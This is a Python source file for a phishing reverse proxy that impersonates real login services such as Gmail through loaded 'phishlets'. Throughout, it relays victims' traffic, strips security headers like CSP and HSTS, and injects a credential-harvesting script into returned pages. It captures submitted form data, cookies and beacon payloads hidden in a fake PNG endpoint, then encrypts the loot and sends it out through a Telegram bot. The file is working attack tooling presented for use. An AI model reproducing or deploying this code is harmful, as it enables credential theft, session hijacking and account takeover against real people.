import asyncio, re, os, json, base64, ssl
from curl_cffi.requests import AsyncSession
from aiohttp import web
from datetime import datetime
from cryptography.fernet import Fernet
from utils import TelegramExfilHandler, TelegramIntelListener, ExfilBuffer
from engine import EngineFingerprint, get_harvest_script, inject_harvest_engine
from phishlets.config_loader import load_phishlet, list_phishlets

EXFIL_KEY = os.environ.get("EXFIL_KEY", "MDEyMzQ1Njc4OTAxMjM0NTY3ODkwMTIzNDU2Nzg5MDE=")
CIPHER = Fernet(EXFIL_KEY.encode())
BUFFER = ExfilBuffer()
FALLBACK_TARGET = "https://www.google.com"
BOT_TOKEN, CHAT_ID = os.environ.get("TELEGRAM_BOT_TOKEN"), os.environ.get("TELEGRAM_CHAT_ID")

async def exfiltrate_data(data, ua=None):
    try:
        data["ts"] = datetime.now().isoformat()
        if ua: data["ua"] = ua
        encrypted = CIPHER.encrypt(json.dumps(data).encode()).decode()
        BUFFER.append(encrypted)
        global BOT_TOKEN, CHAT_ID
        if BOT_TOKEN and CHAT_ID:
            handler = TelegramExfilHandler(BOT_TOKEN, CHAT_ID)
            await handler.send_intel_notification(data)
    except: pass

async def proxy_handler(request: web.Request):
    service = request.match_info.get('phishlet', 'gmail')
    try:
        config = load_phishlet(service)
    except:
        return web.Response(text="Service Unavailable", status=404)

    target_host = config.get('target') or config.get('target_domain')
    if not target_host:
        return web.Response(status=500)
    
    path = request.match_info.get('path', '/')
    query = request.query_string
    target_url = f"https://{target_host}{path}{'?' + query if query else ''}"
    
    method = request.method
    request_payload = await request.read()
    
    headers = dict(request.headers)
    for h in ["Host", "Content-Length", "Accept-Encoding", "Connection", "Alt-Svc", "Upgrade-Insecure-Requests"]:
        headers.pop(h, None)
    
    headers.update({
        "Host": target_host,
        "Origin": f"https://{target_host}",
        "Referer": f"https://{target_host}/",
        "User-Agent": request.headers.get("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36")
    })

    try:
        async with AsyncSession(impersonate="chrome120", verify=False) as session:
            domain_parts = target_host.split('.')
            cookie_domain = f".{domain_parts[-2]}.{domain_parts[-1]}" if len(domain_parts) > 1 else target_host
            for k, v in request.cookies.items():
                session.cookies.set(k, v, domain=cookie_domain)
            
            resp = await session.request(
                method=method, 
                url=target_url, 
                headers=headers, 
                data=request_payload,
                allow_redirects=False,
                timeout=30
            )
            
            content = resp.content
            status = resp.status_code
            resp_headers = dict(resp.headers)
            
            if method == "POST":
                try:
                    post_body = await request.post()
                    asyncio.create_task(exfiltrate_data({"type":"PHISHLET_POST", "phishlet":service, "ip":request.remote, "data":dict(post_body)}, ua=headers.get("User-Agent")))
                except: pass

            content_type = resp_headers.get("Content-Type", "").lower()
            if "text/html" in content_type:
                try:
                    html_source = content.decode('utf-8', errors='ignore')
                    content = inject_harvest_engine(html_source).encode()
                except: pass
            
            for h in ["Content-Security-Policy", "X-Frame-Options", "X-Content-Type-Options", "Transfer-Encoding", "Content-Encoding", "Content-Length", "Strict-Transport-Security", "X-XSS-Protection", "Cross-Origin-Opener-Policy", "Content-Security-Policy-Report-Only"]:
                resp_headers.pop(h, None)
            
            if status in (301, 302, 303, 307, 308):
                location = resp_headers.get("Location", "")
                if location.startswith("/"):
                    resp_headers["Location"] = f"{request.scheme}://{request.host}/phish/{service}{location}"
                elif target_host in location:
                    stripped_loc = location.split(target_host)[-1]
                    resp_headers["Location"] = f"{request.scheme}://{request.host}/phish/{service}{stripped_loc}"
            
            response = web.Response(body=content, status=status, headers=resp_headers)
            for k, v in resp.cookies.get_dict().items():
                response.set_cookie(k, v, path='/')
            
            return response

    except Exception as e:
        return web.Response(status=502)

async def resource_handler(request):
    p, ip, ua = request.path, request.remote, request.headers.get("User-Agent", "Unknown")
    
    if p == "/deliver":
        return web.json_response({"status":"ready","hook_url":f"{request.scheme}://{request.host}/v1/harvest.js"})

    if p == "/deliver.js":
        try:
            with open("static/deliver.js", "r") as f:
                return web.Response(text=f.read(), content_type="application/javascript")
        except:
            return web.Response(status=404)

    if p == "/harvest":
        try:
            data = await request.json()
            await exfiltrate_data({"type":"PHISHLET", "ip":ip, "data":data}, ua=ua)
        except: pass
        return web.Response(text="OK", headers={'Access-Control-Allow-Origin': '*'})

    if p == "/v1/harvest.js":
        return web.Response(text=get_harvest_script(), content_type='application/javascript', headers={'Access-Control-Allow-Origin': '*'})

    if p == "/static/v1/css/pixel.png":
        try:
            d = await request.read()
            payload = json.loads(base64.b64decode(d).decode())
            asyncio.create_task(exfiltrate_data({"type":"BEACON", "ip":ip, "data":payload}, ua=ua))
        except: pass
        return web.Response(status=200, body=b'\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00\x1f\x15\xc4\x89\x00\x00\x00\nIDATx\x9cc\x00\x01\x00\x00\x05\x00\x01\r\n-\xb4\x00\x00\x00\x00IEND\xaeB`\x82', headers={'Access-Control-Allow-Origin': '*'})

    return web.Response(status=404)

async def start_tunnel():
    app = web.Application()
    app.router.add_route('*', '/phish/{phishlet}{path:.*}', proxy_handler)
    app.router.add_route("*", "/{path:.*}", resource_handler)
    
    config_file = 'campaign_config.json'
    if os.path.exists(config_file):
        try:
            with open(config_file, 'r') as f:
                conf = json.load(f)
                global BOT_TOKEN, CHAT_ID
                BOT_TOKEN = conf.get('telegram_token', BOT_TOKEN)
                CHAT_ID = conf.get('telegram_chat_id', CHAT_ID)
        except: pass
        
    if BOT_TOKEN and CHAT_ID: 
        asyncio.create_task(TelegramIntelListener(BOT_TOKEN, CHAT_ID).start_listener(BUFFER, {}, {}))
    return app

if __name__ == "__main__":
    web.run_app(start_tunnel(), host='0.0.0.0', port=int(os.environ.get("PORT", 8081)))
